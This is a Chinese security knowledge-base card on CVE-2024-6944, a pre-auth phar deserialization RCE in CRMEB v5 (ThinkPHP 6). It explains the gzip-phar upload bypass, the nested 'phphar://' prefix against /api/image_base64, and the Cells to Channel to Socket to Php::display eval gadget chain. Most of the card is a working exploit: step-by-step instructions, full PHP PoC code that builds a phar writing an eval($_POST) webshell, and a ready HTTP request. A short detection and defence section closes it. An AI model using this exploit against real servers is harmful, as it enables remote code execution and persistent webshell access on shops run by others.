---
id: web-php-deserialization-crmeb-image-base64-phar-cells-thinkphp-display-rce
title: CRMEB v5 前台 phar 反序列化 RCE（CVE-2024-6944）：头像上传 gzip phar，/api/image_base64 嵌套前缀还原 phar:// 触发 PhpSpreadsheet Cells→ThinkPHP 日志链 eval 写马
type: scenario
domain: web
path: web/php/deserialization
technique: crmeb-phar-image-base64-cells-thinkphp-display-rce
tags:
- php
- phar
- deserialization
- crmeb
- thinkphp
- phpspreadsheet
- pop-chain
- file-upload
- rce
cve:
- CVE-2024-6944
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1157
  verified_at: '2026-12-13T13:16:51+08:00'
  notes: 已对照原文通读全文与8张图片核对；头像/客服上传、gzip 绕内容黑名单、Cells到Channel到Socket到Php display 下游链、image_base64 触发面均与原文一致；原文 code 参数示例写法不可执行，卡内采用单次替换后能还原 phar:// 的嵌套构造并注明边界
url: /docs/web/php/deserialization/web-php-deserialization-crmeb-image-base64-phar-cells-thinkphp-display-rce/
draft: false
kb_aliases:
- CVE-2024-6944
- CRMEB phar 反序列化
- image_base64 phar 触发
- PhpSpreadsheet Collection Cells __destruct
- think\log\Channel __call
- format_head Php display eval
- CRMEB 前台 RCE
---

## 一句话结论

CRMEB v5（ThinkPHP 6 商城）前台用户头像/客服会话图片上传会原样保存文件内容，把恶意 phar 用 gzip 压缩后改名 `.jpg` 即可绕过上传内容黑名单；再把 `phphar://ar://<上传路径>.jpg` 传给 `/api/image_base64` 的 `code` 参数，`put_image()` 里单次 `str_replace('phar://','')` 会把它还原成 `phar://...jpg`，`readfile()` 打开时反序列化 phar metadata，沿 `PhpSpreadsheet Cells::__destruct → think\log\Channel::__call → record → Socket::save → App::invoke(format_head) → think\view\driver\Php::display` 在 `eval('?>'.$content)` 处执行任意 PHP，写入 WebShell。

## 原理

- **上传面**：`upload_image`（头像）与客服会话图片都通过 `UploadService` 保存到 `store/comment`，内容不做重编码；上传校验里的 `checkFileContent` 用正则黑名单匹配 `think|app|php|log|phar|Socket|Channel|Flysystem|Psr6Cache|Request|eval` 等明文。phar 本体（stub/manifest/序列化 metadata）必然含这些字符串，但 gzip 压缩后字节流中不再有明文，检测失效；文件名改成 `.jpg` 通过后缀校验。
- **触发面**：`/api/image_base64` 接收 `image`/`code` 两个路径参数。守卫逻辑是“路径不以图片后缀结尾且包含 `phar://` 才拒绝”，因此让路径以 `.jpg` 结尾即可先行通过；随后 `put_image($url)` 对 URL 做**一次** `str_replace('phar://', '', $url)` 再 `readfile($url)`。单次替换不做循环校验，用嵌套写法 `phphar://ar://path.jpg`：中间的 `phar://` 被删除后，“ph”与“ar://path.jpg”拼接，恰好还原出 `phar://path.jpg`，readfile 按 phar 包装器打开上传文件。
- **gadget 链**（与 ThinkPHP ≤6.0.13 的 Psr6Cache 链共用下游）：
  1. `PhpOffice\PhpSpreadsheet\Collection\Cells::__destruct()` 调 `$this->cache->deleteMultiple(...)`；把 `cache` 设为 `think\log\Channel` 后方法不存在，落入 `Channel::__call`。
  2. `Channel::__call($method,$parameters)` 转成 `log() → record($message,...)`；`lazy=false` 时 `record()` 末尾无条件 `$this->save()`。
  3. `Channel::save()` 调 `$this->logger->save($log)`；`logger=think\log\driver\Socket` 进入 `Socket::save()`，`check()` 在 `config['force_client_ids']` 为真且 `allow_client_ids` 为空时通过。
  4. `Socket::save()` 中 `$this->config['debug']` 为真时，经 `$this->app->exists('request')`（`App::$instances` 预置 `think\Request`）取 `url(true)`，再 `$this->app->invoke($this->config['format_head'], [$currentUri])`。
  5. 容器 `invoke` 把 `format_head = [think\view\driver\Php, 'display']` 当可调用数组反射执行；`Php::display($content)` 里 `eval('?>' . $content)`，`content` 来自可控 `Request->url` 的 `<?php file_put_contents(...); ?>`，`?>` 之后的 PHP 代码被执行，向前台上传目录写入一句话木马。
- 为什么成立：文件上传只防“明文关键字”不防压缩；URL 守卫把“包含 phar://”与“图片后缀”做成可同时满足的条件；`str_replace` 单次剥离可被嵌套构造还原；ThinkPHP 的日志/容器/视图组件组合天然提供了“任意可调用数组 → Php::display eval”的放大器。

## 触发条件

- 目标为 CRMEB v5（ThinkPHP 6 + PhpSpreadsheet），存在前台用户注册/登录能力（注册需验证码时可先由后台建号）。
- 攻击者可访问头像上传或客服会话图片上传，且上传目录/文件名可通过返回值或路径规律确定。
- `/api/image_base64` 可访问（前台接口），`code` 参数能传入自定义路径；上传文件所在路径对 PHP 进程可读。
- PHP < 8.0 时 `phar://` 打开会自动反序列化 metadata（原文环境 PHP 7.3.4）；PHP 8+ 需应用显式反序列化，链不直接成立。
- classpath 含 `PhpOffice\PhpSpreadsheet`、`think\log\Channel`/`driver\Socket`、`think\view\driver\Php`、`think\App`。

## 利用步骤

1. 注册/登录前台账号（可用后台创建的用户），确认头像上传或客服对话上传可用，记录上传返回的 URL/路径。
2. 按链构造 phar 的 metadata：`Cells(cache=Channel(logger=Socket, lazy=false))`；`Socket.config = ['debug'=>true,'force_client_ids'=>1,'allow_client_ids'=>'','format_head'=>[Php::class,'display']]`、`Socket.app = App(instances=['think\Request'=>Request(url='<?php file_put_contents("<上传目录>/shell.php","<?php eval($_POST[1]); ?>",FILE_APPEND); ?>')])`。
3. `ini_set('phar.readonly',0)` 生成 phar，任意 `addFromString('x.jpg','666')`；gzip 压缩后把文件名改回 `.jpg`。
4. 通过头像/客服上传该 `.jpg`（内容为 gzip 后的 phar），记录真实存储路径。
5. 请求 `POST /api/image_base64`，`code=phphar://ar://<真实路径>.jpg`；守卫因 `.jpg` 后缀放行，`put_image` 还原 `phar://` 并 `readfile`，metadata 反序列化触发链。
6. 访问写出的 `shell.php`，用密码连接或直接执行命令；按需把 file_put_contents 内容换成更强载荷。
7. 若目标 phar 解析对压缩有要求，确保文件仍是合法 gzip 容器；路径中若缺 `.jpg` 后缀，需改用其它能绕过守卫的写法。

## PoC

```php
<?php
namespace PhpOffice\PhpSpreadsheet\Collection { class Cells {
    private $cache;
    public function __construct($c){ $this->cache = $c; }
} }
namespace think\log { class Channel {
    protected $logger; protected $lazy = false;
    public function __construct($l){ $this->logger = $l; }
} }
namespace think { class Request {
    protected $url;
    public function __construct(){ $this->url = '<?php file_put_contents("/var/www/public/uploads/store/comment/20240929/shell.php", \'<?php eval($_POST[1]); ?>\', FILE_APPEND); ?>'; }
} class App {
    protected $instances = [];
    public function __construct(){ $this->instances = ['think\Request' => new Request()]; }
} }
namespace think\view\driver { class Php {} }
namespace think\log\driver { class Socket {
    protected $config = []; protected $app;
    public function __construct(){
        $this->config = [
            'debug' => true,
            'force_client_ids' => 1,
            'allow_client_ids' => '',
            'format_head' => [new \think\view\driver\Php, 'display'],
        ];
        $this->app = new \think\App();
    }
} }
namespace {
    $socket = new think\log\driver\Socket();
    $channel = new think\log\Channel($socket);
    $payload = new PhpOffice\PhpSpreadsheet\Collection\Cells($channel);
    ini_set('phar.readonly', 0);
    $p = new Phar('exp.phar');
    $p->startBuffering();
    $p->setStub('<?php __HALT_COMPILER(); ?>');
    $p->setMetadata($payload);
    $p->addFromString('x.jpg', '666');
    $p->stopBuffering();
    // 生成后 gzip 压缩并把文件名改回 .jpg，再经头像/客服上传
}
```

```http
POST /api/image_base64 HTTP/1.1
Host: target
Authori-zation: Bearer <前台 JWT>
Content-Type: application/x-www-form-urlencoded

image=&code=phphar://ar:///var/www/public/uploads/store/comment/<日期>/<上传文件>.jpg
```

说明：上传目录与日期路径按实际返回值替换；webshell 路径需位于 Web 可访问目录。

## 变体与关联

- 变体：同样下游链可用 `League\Flysystem\Cached\Storage\Psr6Cache` 作入口（CVE-2022-38352），见 [[web-php-deserialization-thinkphp6-psr6cache-channel-socket-invoke-display-eval]]；本卡新增的是 CRMEB 前台 phar 触发面与 `PhpSpreadsheet Cells` 入口。
- 变体：`format_head` 换成其它 `[class,method]` 可调用数组可改变最终 sink；`Request->url` 内容可换成直接执行命令、写文件或内存马。
- 关联：[[web-php-deserialization-compressed-phar-include-bypass]]（gzip 压缩 phar 绕内容检测的通用原理）；[[web-php-deserialization-phar-single-strreplace-nested-prefix-bypass]]（本链用到的单次替换嵌套前缀绕过）；[[web-php-deserialization-phar-read-uploaded-image-pop-chain]]（上传图片后缀 phar + 读取触发的通用形态）。
- 边界：PHP 8+ 不再自动反序列化 phar metadata；上传点若对图片做二次编码/缩略图则 phar 结构被破坏；`league/flysystem` 或相关类被裁剪、`format_head` 过滤、`think\Request` 不可预置时下游链失效。

## 检测与防御

- 检测：上传目录出现 `.jpg` 但内容为 gzip（`1F 8B` 魔数）或 phar 特征的文件；`/api/image_base64` 的 `code` 参数出现 `phar`、`phphar`、`ar://` 等嵌套写法；模板/日志中出现 `format_head` 指向 `display` 的序列化对象；Web 目录新增 PHP 文件。
- 防御：升级 CRMEB/ThinkPHP 修复版本；图片上传做二次解码/重编码（彻底破坏 phar 结构）并扫描解压后内容；对用户可控路径禁用 `phar://` 及所有包装器（校验时先规范化再匹配，拒绝而非单次替换）；PHP 8+ 或禁用 phar 反序列化；`format_head` 等配置项不接受外部可序列化数据。
- 加固：上传与读取路径使用服务端生成的 ID 映射，不把 URL 直接交给 readfile；对反序列化入口使用 `allowed_classes` 白名单；把上传目录放到不可执行的独立域名/存储。
